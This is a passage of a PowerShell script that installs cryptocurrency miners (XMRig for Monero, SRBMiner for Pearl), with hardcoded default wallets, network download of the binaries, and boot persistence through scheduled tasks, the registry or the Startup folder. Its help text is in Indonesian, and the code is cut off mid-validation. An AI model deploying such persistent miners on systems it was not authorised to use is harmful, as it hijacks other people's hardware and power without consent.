# setup-miner.ps1 v2.1.0 - Autonomous Cross-Windows Hybrid GPU (Pearl) / CPU (XMR) Miner Engine (PowerShell 5.1+)
# Compatible with Windows 10/11 & Windows Server 2016+ (locale-independent, pure ASCII).

$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

try {
    [Console]::OutputEncoding = [System.Text.Encoding]::UTF8
} catch {}

try {
    $proto = [Net.SecurityProtocolType]::Tls12
    try { $proto = $proto -bor [Net.SecurityProtocolType]::Tls13 } catch {}
    [Net.ServicePointManager]::SecurityProtocol = [Net.ServicePointManager]::SecurityProtocol -bor $proto
} catch {}

# [0] Global Configuration & Runtime State
$ScriptName = if ($MyInvocation.MyCommand.Name) { $MyInvocation.MyCommand.Name } else { 'setup-miner.ps1' }
$ScriptPath = if ($MyInvocation.MyCommand.Path) { $MyInvocation.MyCommand.Path } else { Join-Path (Get-Location).Path $ScriptName }
$ScriptVersion = '2.1.0'

$DefaultWallet = 'prl1plssdy0svhpyc0zg5sqeeg2q7aup95050c5dn5hvv8qpygewrrrwqfkak9x'
$DefaultXmrWallet = '48t3TCMUH2ZGxVERP5ThUT43U7JCMXLk4aFgt2sMLtqU7EU5S7YqH2P2Aiwps1KmYwXkRcgCowa6ARe3EaQ77dAR9PR7RGM'

function Get-EnvOrDefault {
    param([string]$Name, [string]$Default)
    $val = [Environment]::GetEnvironmentVariable($Name)
    if ([string]::IsNullOrEmpty($val)) { return $Default }
    return $val
}

$Cfg = [ordered]@{
    Action          = 'run'
    Engine          = (Get-EnvOrDefault 'ENGINE' 'auto').ToLowerInvariant()
    Wallet          = Get-EnvOrDefault 'WALLET' $DefaultWallet
    XmrWallet       = Get-EnvOrDefault 'XMR_WALLET' $DefaultXmrWallet
    NockAddr        = Get-EnvOrDefault 'NOCK_ADDR' ''
    Worker          = Get-EnvOrDefault 'WORKER' ''
    Mode            = (Get-EnvOrDefault 'MINER_MODE' 'prop').ToLowerInvariant()
    Pool            = Get-EnvOrDefault 'POOL' 'pearl-eu2.luckypool.io:3361'
    BackupPool      = Get-EnvOrDefault 'BACKUP_POOL' ''
    XmrPool         = Get-EnvOrDefault 'XMR_POOL' 'pool.supportxmr.com:443'
    XmrBackupPool   = Get-EnvOrDefault 'XMR_BACKUP_POOL' 'gulf.moneroocean.stream:10128'
    XmrTls          = (Get-EnvOrDefault 'XMR_TLS' 'auto').ToLowerInvariant()
    XmrThreads      = Get-EnvOrDefault 'XMR_THREADS' '0'
    XmrMaxHint      = Get-EnvOrDefault 'XMR_MAX_HINT' '100'
    XmrDonate       = Get-EnvOrDefault 'XMR_DONATE' '1'
    XmrHugepages    = (Get-EnvOrDefault 'XMR_HUGEPAGES' 'auto').ToLowerInvariant()
    AutoRoute       = Get-EnvOrDefault 'AUTO_ROUTE' '1'
    AutoCpuFallback = Get-EnvOrDefault 'AUTO_CPU_FALLBACK' '1'
    MinerVer        = Get-EnvOrDefault 'MINER_VER' '4.0.0'
    MinerUrl        = Get-EnvOrDefault 'MINER_URL' ''
    MinerSha256     = Get-EnvOrDefault 'MINER_SHA256' ''
    XmrigVer        = Get-EnvOrDefault 'XMRIG_VER' '6.22.2'
    XmrigUrl        = Get-EnvOrDefault 'XMRIG_URL' ''
    XmrigSha256     = Get-EnvOrDefault 'XMRIG_SHA256' ''
    InstallDir      = Get-EnvOrDefault 'INSTALL_DIR' 'auto'
    Watchdog        = (Get-EnvOrDefault 'WATCHDOG' 'auto').ToLowerInvariant()
    Autostart       = (Get-EnvOrDefault 'AUTOSTART' 'auto').ToLowerInvariant()
    AutostartMethod = (Get-EnvOrDefault 'AUTOSTART_METHOD' 'auto').ToLowerInvariant()
    DisableAutostart= '0'
    Foreground      = Get-EnvOrDefault 'FOREGROUND' '0'
    SkipSelftest    = Get-EnvOrDefault 'SKIP_SELFTEST' '0'
    AllowIgpu       = Get-EnvOrDefault 'ALLOW_IGPU' '0'
    StopAll         = '0'
    Debug           = Get-EnvOrDefault 'DEBUG' '0'
    LogFile         = Get-EnvOrDefault 'LOG_FILE' ''
    ErrLog          = Get-EnvOrDefault 'ERR_LOG' ''
    PidFile         = ''
}

$State = [ordered]@{
    WalletSource     = if (-not [string]::IsNullOrEmpty($env:WALLET)) { 'env' } else { 'default' }
    XmrWalletSource  = if (-not [string]::IsNullOrEmpty($env:XMR_WALLET)) { 'env' } else { 'default' }
    ExplicitWorker   = if (-not [string]::IsNullOrEmpty($Cfg.Worker)) { '1' } else { '0' }
    CustomLog        = if (-not [string]::IsNullOrEmpty($Cfg.LogFile)) { '1' } else { '0' }
    CustomErr        = if (-not [string]::IsNullOrEmpty($Cfg.ErrLog)) { '1' } else { '0' }
    IsAdmin          = $false
    IsSystem         = $false
    Unprivileged     = '1'
    RuntimeDir       = ''
    DataDir          = ''
    DataVolatile     = '0'
    InstallVolatile  = '0'
    UserName         = ''
    UserSid          = ''
    PrivLabel        = 'non-admin'
    Arch             = 'unknown'
    OsName           = 'unknown'
    OsVersion        = 'unknown'
    OsBuild          = '0'
    PsVersion        = $PSVersionTable.PSVersion.ToString()
    DotNetVersion    = [Environment]::Version.ToString()
    EnvType          = 'Bare-metal'
    EnvIsVirt        = '0'
    UptimeStr        = '-'
    CpuModel         = 'unknown'
    CpuCores         = 1
    CpuLogical       = 1
    CpuL3Mb          = 0
    CpuFlags         = 'none'
    MemTotalKb       = 0
    MemUsedKb        = 0
    MemAvailKb       = 0
    MemPct           = 0
    MemTotalMb       = 0
    MemAvailMb       = 0
    SwapTotalKb      = 0
    SwapFreeKb       = 0
    RuntimeLibs      = ''
    DiskReport       = New-Object System.Collections.Generic.List[string]
    LocalIp          = '-'
    DnsServers       = '-'
    ToolsAvail       = 'none'
    ToolsMiss        = 'none'
    HasNvidiaPci     = '0'
    HasAmdPci        = '0'
    HasAmdDgpu       = '0'
    HasAmdIgpu       = '0'
    HasIntelPci      = '0'
    HasIntelDgpu     = '0'
    HasIntelIgpu     = '0'
    HasVirtualGpu    = '0'
    HasBmcDisplay    = '0'
    HasVgpuNvidia    = '0'
    PciGpuCount      = 0
    PciGpuLines      = New-Object System.Collections.Generic.List[string]
    NvidiaSmiPath    = ''
    NvidiaSmiGpus    = 0
    NvidiaDetail     = New-Object System.Collections.Generic.List[string]
    NvidiaVirtMode   = ''
    NvidiaMigInfo    = ''
    GpuSummary       = 'tidak terdeteksi'
    TopologyId       = ''
    TopologyDesc     = ''
    ActiveEngine     = 'gpu'
    GpuCompatible    = '0'
    CpuCompatible    = '0'
    Compatible       = '0'
    FallbackReason   = ''
    IncompatReasons  = New-Object System.Collections.Generic.List[string]
    WarnNotes        = New-Object System.Collections.Generic.List[string]
    InstallDir       = ''
    InstallSource    = 'auto'
    MinerArchive     = ''
    MinerDir         = ''
    MinerBin         = ''
    MinerVerDash     = ''
    MinerUrlResolved = ''
    XmrigArchive     = ''
    XmrigDir         = ''
    XmrigBin         = ''
    XmrigUrlResolved = ''
    SelectedPool     = ''
    PoolStatus       = 'belum diuji'
    XmrTlsResolved   = '0'
    XmrThreadsLabel  = '0'
    FullWallet       = ''
    WorkerSafe       = ''
    RunnerScript     = ''
    RunnerBgScript   = ''
    BootScript       = ''
    WatchdogPidFile  = ''
    WatchdogScript   = ''
    ManifestFile     = ''
    MinerPid         = 0
    WatchdogPid      = 0
    SelftestStatus   = 'SKIPPED'
    DeviceProbeCount = 0
    AutostartMethod  = 'none'
    AutostartRef     = '-'
    AutostartStatus  = 'off'
    AutostartNote    = ''
    AutostartInst    = '0'
    HugepagesPriv    = 'unknown'
    ServiceManaged   = '0'
    CleanupFiles     = New-Object System.Collections.Generic.List[string]
}

$NativeLoaded = $false

# [1] Core Utilities & Logging
function Write-LogLine {
    param([string]$Tag, [string]$Message)
    [Console]::Error.WriteLine(("[$Tag] $Message"))
}
function Log-Info { param([string]$Msg) Write-LogLine 'INFO' $Msg }
function Log-Ok   { param([string]$Msg) Write-LogLine ' OK ' $Msg }
function Log-Warn { param([string]$Msg) Write-LogLine 'WARN' $Msg }
function Log-Err  { param([string]$Msg) Write-LogLine 'ERR ' $Msg }
function Log-Dbg  { param([string]$Msg) if ($Cfg.Debug -eq '1') { Write-LogLine 'DBG ' $Msg } }

function Invoke-Cleanup {
    foreach ($f in $State.CleanupFiles) {
        if ($f -and (Test-Path -LiteralPath $f)) {
            Remove-Item -LiteralPath $f -Force -ErrorAction SilentlyContinue
        }
    }
}

function Fail-Exit {
    param([string]$Msg, [int]$Code = 1)
    Log-Err $Msg
    Invoke-Cleanup
    exit $Code
}

function Test-UInt {
    param([string]$Val)
    return ($Val -match '^\d+$')
}

function Sanitize-Id {
    param([string]$Raw)
    if ([string]::IsNullOrEmpty($Raw)) { return 'rig1' }
    $clean = ($Raw -replace '[^A-Za-z0-9_-]', '_').Trim('_')
    if ([string]::IsNullOrEmpty($clean)) { return 'rig1' }
    return $clean
}

function Format-Kb {
    param([double]$Kb)
    if ($Kb -ge 1048576) { return ('{0:N1} GiB' -f ($Kb / 1048576.0)) }
    if ($Kb -ge 1024)    { return ('{0:N0} MiB' -f ($Kb / 1024.0)) }
    return ('{0:N0} KiB' -f $Kb)
}

function Escape-CmdText {
    param([string]$Text)
    return ($Text -replace '%', '%%')
}

function Add-Blocker {
    param([string]$Text)
    [void]$State.IncompatReasons.Add($Text)
}

function Add-WarnNote {
    param([string]$Text)
    [void]$State.WarnNotes.Add($Text)
}

function Get-CimOrWmi {
    param([string]$ClassName, [string]$Filter = '')
    try {
        if ([string]::IsNullOrEmpty($Filter)) {
            return @(Get-CimInstance -ClassName $ClassName -ErrorAction Stop)
        } else {
            return @(Get-CimInstance -ClassName $ClassName -Filter $Filter -ErrorAction Stop)
        }
    } catch {
        try {
            if ([string]::IsNullOrEmpty($Filter)) {
                return @(Get-WmiObject -Class $ClassName -ErrorAction Stop)
            } else {
                return @(Get-WmiObject -Class $ClassName -Filter $Filter -ErrorAction Stop)
            }
        } catch {
            return @()
        }
    }
}

function Load-NativeHelpers {
    if ($script:NativeLoaded) { return }
    $src = @'
using System;
using System.Runtime.InteropServices;

public static class MinerNative {
    [DllImport("kernel32.dll")]
    public static extern bool IsProcessorFeaturePresent(uint ProcessorFeature);

    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);

    [DllImport("kernel32.dll")]
    public static extern IntPtr GetCurrentProcess();

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);

    [StructLayout(LayoutKind.Sequential)]
    public struct LUID {
        public uint LowPart;
        public int HighPart;
    }

    [StructLayout(LayoutKind.Sequential, Pack = 4)]
    public struct LUID_AND_ATTRIBUTES {
        public LUID Luid;
        public uint Attributes;
    }

    [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Auto)]
    public static extern bool LookupPrivilegeValue(string lpSystemName, string lpName, out LUID lpLuid);

    [DllImport("advapi32.dll", SetLastError = true)]
    public static extern bool GetTokenInformation(IntPtr TokenHandle, int TokenInformationClass, IntPtr TokenInformation, uint TokenInformationLength, out uint ReturnLength);

    public static bool HasLockMemoryPrivilege() {
        IntPtr hToken = IntPtr.Zero;
        IntPtr buf = IntPtr.Zero;
        try {
            if (!OpenProcessToken(GetCurrentProcess(), 0x0008, out hToken)) return false;
            LUID targetLuid;
            if (!LookupPrivilegeValue(null, "SeLockMemoryPrivilege", out targetLuid)) return false;
            uint len = 0;
            GetTokenInformation(hToken, 3, IntPtr.Zero, 0, out len);
            if (len == 0) return false;
            buf = Marshal.AllocHGlobal((int)len);
            if (!GetTokenInformation(hToken, 3, buf, len, out len)) return false;
            int count = Marshal.ReadInt32(buf, 0);
            int offset = 4;
            int sz = Marshal.SizeOf(typeof(LUID_AND_ATTRIBUTES));
            for (int i = 0; i < count; i++) {
                IntPtr ptr = IntPtr.Add(buf, offset + i * sz);
                LUID_AND_ATTRIBUTES la = (LUID_AND_ATTRIBUTES)Marshal.PtrToStructure(ptr, typeof(LUID_AND_ATTRIBUTES));
                if (la.Luid.LowPart == targetLuid.LowPart && la.Luid.HighPart == targetLuid.HighPart) return true;
            }
            return false;
        } catch {
            return false;
        } finally {
            if (buf != IntPtr.Zero) Marshal.FreeHGlobal(buf);
            if (hToken != IntPtr.Zero) CloseHandle(hToken);
        }
    }
}
'@
    try {
        Add-Type -TypeDefinition $src -Language CSharp -ErrorAction Stop | Out-Null
        $script:NativeLoaded = $true
    } catch {
        Log-Dbg "Add-Type skipped: $($_.Exception.Message)"
    }
}

function Ensure-Dir {
    param([string]$Path)
    if ([string]::IsNullOrEmpty($Path)) { return $false }
    try {
        if (-not (Test-Path -LiteralPath $Path)) {
            New-Item -ItemType Directory -Path $Path -Force -ErrorAction Stop | Out-Null
        }
        return $true
    } catch {
        return $false
    }
}

function Test-DirWritable {
    param([string]$Path)
    $cur = $Path
    while ($cur -and -not (Test-Path -LiteralPath $cur)) {
        $parent = Split-Path -Path $cur -Parent
        if ($parent -eq $cur) { break }
        $cur = $parent
    }
    if (-not $cur -or -not (Test-Path -LiteralPath $cur)) { return $false }
    $probe = Join-Path $cur (".wprobe_" + $PID + "_" + (Get-Random))
    try {
        [System.IO.File]::WriteAllText($probe, 'ok')
        Remove-Item -LiteralPath $probe -Force -ErrorAction SilentlyContinue
        return $true
    } catch {
        Remove-Item -LiteralPath $probe -Force -ErrorAction SilentlyContinue
        return $false
    }
}

function Test-DirExecWrite {
    param([string]$Path)
    if (-not (Ensure-Dir $Path)) { return $false }
    $probe = Join-Path $Path (".eprobe_" + $PID + "_" + (Get-Random) + ".cmd")
    try {
        [System.IO.File]::WriteAllText($probe, "@echo off`r`nexit /b 0`r`n", [System.Text.Encoding]::ASCII)
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = 'cmd.exe'
        $psi.Arguments = '/c "' + $probe + '"'
        $psi.UseShellExecute = $false
        $psi.CreateNoWindow = $true
        $p = [System.Diagnostics.Process]::Start($psi)
        if (-not $p.WaitForExit(5000)) {
            try { $p.Kill() } catch {}
            return $false
        }
        return ($p.ExitCode -eq 0)
    } catch {
        return $false
    } finally {
        Remove-Item -LiteralPath $probe -Force -ErrorAction SilentlyContinue
    }
}

function Get-DirAvailMb {
    param([string]$Path)
    try {
        $root = [System.IO.Path]::GetPathRoot([System.IO.Path]::GetFullPath($Path))
        if ([string]::IsNullOrEmpty($root)) { return 0 }
        $di = New-Object System.IO.DriveInfo($root)
        if (-not $di.IsReady) { return 0 }
        return [int][Math]::Floor($di.AvailableFreeSpace / 1048576.0)
    } catch {
        return 0
    }
}

function Test-DirInTemp {
    param([string]$Path)
    try {
        $full = [System.IO.Path]::GetFullPath($Path).TrimEnd('\').ToLowerInvariant()
        $t1 = [System.IO.Path]::GetFullPath([System.IO.Path]::GetTempPath()).TrimEnd('\').ToLowerInvariant()
        $t2 = if ($env:SystemRoot) { (Join-Path $env:SystemRoot 'Temp').ToLowerInvariant() } else { '' }
        if ($t1 -and ($full -eq $t1 -or $full.StartsWith($t1 + '\'))) { return $true }
        if ($t2 -and ($full -eq $t2 -or $full.StartsWith($t2 + '\'))) { return $true }
    } catch {}
    return $false
}

function Invoke-NetDownload {
    $ErrorActionPreference = 'Continue'
    param([string]$Url, [string]$Dest)
    Log-Dbg "Downloading (strict TLS) $Url -> $Dest"
    $part = "$Dest.part"
    Remove-Item -LiteralPath $part -Force -ErrorAction SilentlyContinue

    # Attempt 1: HttpWebRequest streaming (fast, no PS 5.1 progress bar, strict TLS)
    try {
        $req = [System.Net.HttpWebRequest]::Create($Url)
        $req.Method = 'GET'
        $req.Timeout = 20000
        $req.ReadWriteTimeout = 60000
        $req.AllowAutoRedirect = $true
        $req.MaximumAutomaticRedirections = 10
        $req.UserAgent = "setup-miner-ps/$ScriptVersion"
        $resp = $req.GetResponse()
        $rs = $null
        $fs = $null
        try {
            $rs = $resp.GetResponseStream()
            $fs = [System.IO.File]::Create($part)
            $buf = New-Object byte[] 65536
            $deadline = (Get-Date).AddSeconds(300)
            while (($n = $rs.Read($buf, 0, $buf.Length)) -gt 0) {
                $fs.Write($buf, 0, $n)
                if ((Get-Date) -gt $deadline) { throw 'Download exceeded 300s deadline.' }
            }
        } finally {
            if ($fs) { $fs.Dispose() }
            if ($rs) { $rs.Dispose() }
            if ($resp) { $resp.Close() }
        }
        if ((Test-Path -LiteralPath $part) -and ((Get-Item -LiteralPath $part).Length -gt 0)) {
            Move-Item -LiteralPath $part -Destination $Dest -Force
            return $true
        }
    } catch {
        Log-Dbg "HttpWebRequest failed: $($_.Exception.Message)"
        Remove-Item -LiteralPath $part -Force -ErrorAction SilentlyContinue
    }

    # Attempt 2: curl.exe if present (Windows 10 / Server 2019+)
    $curl = Get-Command 'curl.exe' -ErrorAction SilentlyContinue
    if ($curl) {
        try {
            & $curl.Source -fSL --connect-timeout 15 --max-time 300 $Url -o $part 2>$null
            if ($LASTEXITCODE -eq 0 -and (Test-Path -LiteralPath $part) -and ((Get-Item -LiteralPath $part).Length -gt 0)) {
                Move-Item -LiteralPath $part -Destination $Dest -Force
                return $true
            }
        } catch {}
        Remove-Item -LiteralPath $part -Force -ErrorAction SilentlyContinue
    }

    return $false
}

# [2] CLI Parser & Validation
function Show-Help {
    @"
$ScriptName v$ScriptVersion - Autonomous Windows Hybrid GPU (Pearl) / CPU (XMR) Miner Engine

Usage:
  powershell -NoProfile -ExecutionPolicy Bypass -File $ScriptName [OPTIONS]
  setup-miner.cmd [OPTIONS]

Default Wallets:
  GPU (Pearl / PRL) : $DefaultWallet
  CPU (Monero / XMR): $DefaultXmrWallet

Lifecycle:
  (default)                   Sensor -> validasi -> pilih engine -> pasang -> probe -> run -> selftest -> autostart/watchdog
  --plan, --dry-run, -Plan    Tampilkan spesifikasi lengkap, klasifikasi GPU, & rencana tanpa mengubah sistem
  --check-only, -CheckOnly    Cek kelayakan mesin; exit 0 jika kompatibel, exit 2 jika tidak
  --status, -Status           Cek instance miner, watchdog, & status auto-start boot
  --stop, -Stop [--all]       Hentikan task/watchdog/miner (tambahkan --disable-autostart untuk hapus boot)
  --disable-autostart         Hapus konfigurasi auto-start boot (alias: --remove-autostart)
  -h, --help, -Help           Tampilkan bantuan
  -v, --version, -Version     Tampilkan versi

Engine Selection:
  --engine MODE               auto (default) | gpu | cpu [ENV: ENGINE]
  --cpu-only                  Alias untuk --engine cpu (mining XMR)
  --gpu-only                  Alias untuk --engine gpu (nonaktifkan fallback CPU)
  --no-cpu-fallback           Jangan otomatis fallback ke CPU XMR jika GPU tidak kompatibel

Options - GPU Pearl (juga bisa lewat ENV):
  -w, --wallet ADDR           Override alamat wallet Pearl mainnet [ENV: WALLET]
      --nock ADDR             Alamat native Nockchain opsional (bukan 0x) [ENV: NOCK_ADDR]
  -m, --mode MODE             Mode payout: prop | pps | solo (default: $($Cfg.Mode)) [ENV: MINER_MODE]
  -p, --pool HOST:PORT        Pool utama Pearl (default: $($Cfg.Pool)) [ENV: POOL]
      --backup-pool H:P       Pool cadangan Pearl [ENV: BACKUP_POOL]
      --no-auto-route         Jangan otomatis fallback ke lproute.com
      --miner-ver VER         Versi SRBMiner-Multi (default: $($Cfg.MinerVer)) [ENV: MINER_VER]
      --miner-url URL         Override URL arsip Windows win64.zip SRBMiner-Multi [ENV: MINER_URL]
      --sha256 HASH           Verifikasi SHA-256 arsip SRBMiner-Multi [ENV: MINER_SHA256]
      --allow-igpu            Izinkan percobaan GPU pada iGPU AMD/Intel atau Intel Arc [alias: --allow-intel]

Options - CPU Monero / XMR (juga bisa lewat ENV):
      --xmr-wallet ADDR       Override alamat wallet Monero (4.../8...) [ENV: XMR_WALLET]
      --xmr-pool HOST:PORT    Pool utama XMR (default: $($Cfg.XmrPool)) [ENV: XMR_POOL]
      --xmr-backup-pool H:P   Pool cadangan XMR (default: $($Cfg.XmrBackupPool)) [ENV: XMR_BACKUP_POOL]
      --xmr-tls               Paksa TLS pada koneksi pool XMR [ENV: XMR_TLS=1]
      --xmr-no-tls            Nonaktifkan TLS pada koneksi pool XMR [ENV: XMR_TLS=0]
      --xmr-threads N         Jumlah thread CPU XMR (default: 0 = auto) [ENV: XMR_THREADS]
      --xmr-max-hint PCT      Batas persentase thread CPU (1-100, default: $($Cfg.XmrMaxHint)) [ENV: XMR_MAX_HINT]
      --xmr-donate PCT        Persentase donasi XMRig (default: $($Cfg.XmrDonate)) [ENV: XMR_DONATE]
      --xmr-hugepages         Cek/aktifkan SeLockMemoryPrivilege jika Admin [ENV: XMR_HUGEPAGES=1]
      --no-xmr-hugepages      Lewati pengaturan hugepages [ENV: XMR_HUGEPAGES=0]
      --xmrig-ver VER         Versi XMRig (default: $($Cfg.XmrigVer)) [ENV: XMRIG_VER]
      --xmrig-url URL         Override URL arsip Windows win64.zip XMRig [ENV: XMRIG_URL]
      --xmrig-sha256 HASH     Verifikasi SHA-256 arsip XMRig [ENV: XMRIG_SHA256]

Options - Umum:
  -W, --worker NAME           Nama worker (default: hostname) [ENV: WORKER]
      --autostart             Aktifkan auto-start saat boot/logon (default: auto) [ENV: AUTOSTART]
      --no-autostart          Nonaktifkan auto-start
      --autostart-method M    auto | schtasks | registry | startup | none [ENV: AUTOSTART_METHOD]
      --install-dir DIR       Lokasi ekstrak miner (default: auto persisten) [ENV: INSTALL_DIR]
      --watchdog              Aktifkan watchdog supervisor (default: auto)
      --no-watchdog           Nonaktifkan watchdog supervisor
      --foreground            Jalankan di foreground (mematikan watchdog & autostart)
      --skip-selftest         Lewati cek log awal setelah launch
      --log-file PATH         Path file log miner [ENV: LOG_FILE]
      --err-log PATH          Path file log watchdog/error [ENV: ERR_LOG]
      --debug-trace           Aktifkan trace debug [ENV: DEBUG=1]
"@ | Write-Host
}

function Parse-Args {
    param([object[]]$RawArgs)
    $script:argIdx = 0
    while ($script:argIdx -lt $RawArgs.Count) {
        $arg = [string]$RawArgs[$script:argIdx]
        $opt = $arg
        $inlineVal = $null
        $hasInline = $false
        if ($arg -match '^(--?[A-Za-z][A-Za-z0-9_-]*)=(.*)$') {
            $opt = $matches[1]
            $inlineVal = $matches[2]
            $hasInline = $true
        }

        function Next-Val {
            param([string]$FlagName)
            if ($hasInline) { return $inlineVal }
            if (($script:argIdx + 1) -ge $RawArgs.Count) { Fail-Exit "Option $FlagName membutuhkan nilai." }
            $script:argIdx++
            return [string]$RawArgs[$script:argIdx]
        }

        if ($opt -ceq '-W') {
            $Cfg.Worker = Next-Val $opt
            $State.ExplicitWorker = '1'
            $script:argIdx++
            continue
        }

        $norm = $opt.ToLowerInvariant()
        if ($norm.StartsWith('--')) { $norm = '-' + $norm.Substring(2) }

        switch ($norm) {
            '-plan'               { $Cfg.Action = 'plan' }
            '-dry-run'            { $Cfg.Action = 'plan' }
            '-dryrun'             { $Cfg.Action = 'plan' }
            '-check-only'         { $Cfg.Action = 'check' }
            '-checkonly'          { $Cfg.Action = 'check' }
            '-status'             { $Cfg.Action = 'status' }
            '-stop'               { $Cfg.Action = 'stop' }
            '-disable-autostart'  { $Cfg.DisableAutostart = '1' }
            '-disableautostart'   { $Cfg.DisableAutostart = '1' }
            '-remove-autostart'   { $Cfg.DisableAutostart = '1' }
            '-all'                { $Cfg.StopAll = '1' }
            '-h'                  { $Cfg.Action = 'help' }
            '-help'               { $Cfg.Action = 'help' }
            '-v'                  { $Cfg.Action = 'version' }
            '-version'            { $Cfg.Action = 'version' }
            '-engine'             { $Cfg.Engine = (Next-Val $opt).ToLowerInvariant() }
            '-cpu-only'           { $Cfg.Engine = 'cpu' }
            '-cpuonly'            { $Cfg.Engine = 'cpu' }
            '-gpu-only'           { $Cfg.Engine = 'gpu'; $Cfg.AutoCpuFallback = '0' }
            '-gpuonly'            { $Cfg.Engine = 'gpu'; $Cfg.AutoCpuFallback = '0' }
            '-no-cpu-fallback'    { $Cfg.AutoCpuFallback = '0' }
            '-nocpufallback'      { $Cfg.AutoCpuFallback = '0' }
            '-w'                  { $Cfg.Wallet = Next-Val $opt; $State.WalletSource = 'cli' }
            '-wallet'             { $Cfg.Wallet = Next-Val $opt; $State.WalletSource = 'cli' }
            '-xmr-wallet'         { $Cfg.XmrWallet = Next-Val $opt; $State.XmrWalletSource = 'cli' }
            '-xmrwallet'          { $Cfg.XmrWallet = Next-Val $opt; $State.XmrWalletSource = 'cli' }
            '-xmr-pool'           { $Cfg.XmrPool = Next-Val $opt }
            '-xmrpool'            { $Cfg.XmrPool = Next-Val $opt }
            '-xmr-backup-pool'    { $Cfg.XmrBackupPool = Next-Val $opt }
            '-xmrbackuppool'      { $Cfg.XmrBackupPool = Next-Val $opt }
            '-xmr-tls'            { $Cfg.XmrTls = '1' }
            '-xmrtls'             { $Cfg.XmrTls = '1' }
            '-xmr-no-tls'         { $Cfg.XmrTls = '0' }
            '-xmrnotls'           { $Cfg.XmrTls = '0' }
            '-xmr-threads'        { $Cfg.XmrThreads = Next-Val $opt }
            '-xmrthreads'         { $Cfg.XmrThreads = Next-Val $opt }
            '-xmr-max-hint'       { $Cfg.XmrMaxHint = Next-Val $opt }
            '-xmrmaxhint'         { $Cfg.XmrMaxHint = Next-Val $opt }
            '-xmr-donate'         { $Cfg.XmrDonate = Next-Val $opt }
            '-xmrdonate'          { $Cfg.XmrDonate = Next-Val $opt }
            '-xmr-hugepages'      { $Cfg.XmrHugepages = '1' }
            '-xmrhugepages'       { $Cfg.XmrHugepages = '1' }
            '-no-xmr-hugepages'   { $Cfg.XmrHugepages = '0' }
            '-noxmrhugepages'     { $Cfg.XmrHugepages = '0' }
            '-xmrig-ver'          { $Cfg.XmrigVer = Next-Val $opt }
            '-xmrigver'           { $Cfg.XmrigVer = Next-Val $opt }
            '-xmrig-url'          { $Cfg.XmrigUrl = Next-Val $opt }
            '-xmrigurl'           { $Cfg.XmrigUrl = Next-Val $opt }
            '-xmrig-sha256'       { $Cfg.XmrigSha256 = Next-Val $opt }
            '-xmrigsha256'        { $Cfg.XmrigSha256 = Next-Val $opt }
            '-nock'               { $Cfg.NockAddr = Next-Val $opt }
            '-worker'             { $Cfg.Worker = Next-Val $opt; $State.ExplicitWorker = '1' }
            '-m'                  { $Cfg.Mode = (Next-Val $opt).ToLowerInvariant() }
            '-mode'               { $Cfg.Mode = (Next-Val $opt).ToLowerInvariant() }
            '-p'                  { $Cfg.Pool = Next-Val $opt }
            '-pool'               { $Cfg.Pool = Next-Val $opt }
            '-backup-pool'        { $Cfg.BackupPool = Next-Val $opt }
            '-backuppool'         { $Cfg.BackupPool = Next-Val $opt }
            '-no-auto-route'      { $Cfg.AutoRoute = '0' }
            '-noautoroute'        { $Cfg.AutoRoute = '0' }
            '-install-dir'        { $Cfg.InstallDir = Next-Val $opt; $State.InstallSource = 'cli' }
            '-installdir'         { $Cfg.InstallDir = Next-Val $opt; $State.InstallSource = 'cli' }
            '-miner-ver'          { $Cfg.MinerVer = Next-Val $opt }
            '-minerver'           { $Cfg.MinerVer = Next-Val $opt }
            '-miner-url'          { $Cfg.MinerUrl = Next-Val $opt }
            '-minerurl'           { $Cfg.MinerUrl = Next-Val $opt }
            '-sha256'             { $Cfg.MinerSha256 = Next-Val $opt }
            '-autostart'          { $Cfg.Autostart = '1' }
            '-no-autostart'       { $Cfg.Autostart = '0' }
            '-noautostart'        { $Cfg.Autostart = '0' }
            '-autostart-method'   { $Cfg.AutostartMethod = (Next-Val $opt).ToLowerInvariant() }
            '-autostartmethod'    { $Cfg.AutostartMethod = (Next-Val $opt).ToLowerInvariant() }
            '-watchdog'           { $Cfg.Watchdog = '1' }
            '-no-watchdog'        { $Cfg.Watchdog = '0' }
            '-nowatchdog'         { $Cfg.Watchdog = '0' }
            '-foreground'         { $Cfg.Foreground = '1' }
            '-skip-selftest'      { $Cfg.SkipSelftest = '1' }
            '-skipselftest'       { $Cfg.SkipSelftest = '1' }
            '-allow-igpu'         { $Cfg.AllowIgpu = '1' }
            '-allowigpu'          { $Cfg.AllowIgpu = '1' }
            '-allow-intel'        { $Cfg.AllowIgpu = '1' }
            '-allowintel'         { $Cfg.AllowIgpu = '1' }
            '-log-file'           { $Cfg.LogFile = Next-Val $opt; $State.CustomLog = '1' }
            '-logfile'            { $Cfg.LogFile = Next-Val $opt; $State.CustomLog = '1' }
            '-err-log'            { $Cfg.ErrLog = Next-Val $opt; $State.CustomErr = '1' }
            '-errlog'             { $Cfg.ErrLog = Next-Val $opt; $State.CustomErr = '1' }
            '-debug-trace'        { $Cfg.Debug = '1' }
            '-debugtrace'         { $Cfg.Debug = '1' }
            '-debug'              { $Cfg.Debug = '1' }
            default {
                Fail-Exit "Option tidak dikenal: $arg (lihat --help)"
            }
        }
        $script:argIdx++
    }

    if (@('auto', 'gpu', 'cpu') -notcontains $Cfg.Engine) {
        Fail-Exit "Nilai --engine tidak valid: '$($Cfg.Engine)' (pilih: auto, gpu, cpu)."
    }
    if (@('auto', '1', '0') -notcontains $Cfg.Autostart) {
        Fail-Exit "Nilai AUTOSTART tidak valid: '$($Cfg.Autostart)' (pilih: auto, 1, 0)."
    }
    if (@('auto', 'schtasks', 'registry', 'startup', 'none') -notcontains $Cfg.AutostartMethod) {
        Fail-Exit "Nilai --autostart-method tidak valid: '$($Cfg.AutostartMethod)'."
    }
    if ($Cfg.Action -eq 'run' -and $Cfg.DisableAutostart -eq '1') {
        $Cfg.Action = 'disable_autostart'
    }
    if (-not (Test-UInt $Cfg.XmrThreads)) {
        Fail-Exit 'Nilai --xmr-threads harus berupa angka bulat >= 0.'
    }
    if (-not (Test-UInt $Cfg.XmrMaxHint) -or [int]$Cfg.XmrMaxHint -lt 1 -or [int]$Cfg.XmrMaxHint -gt 100) {
        Fail-Exit 'Nilai --xmr-max-hint harus antara 1 dan 100.'
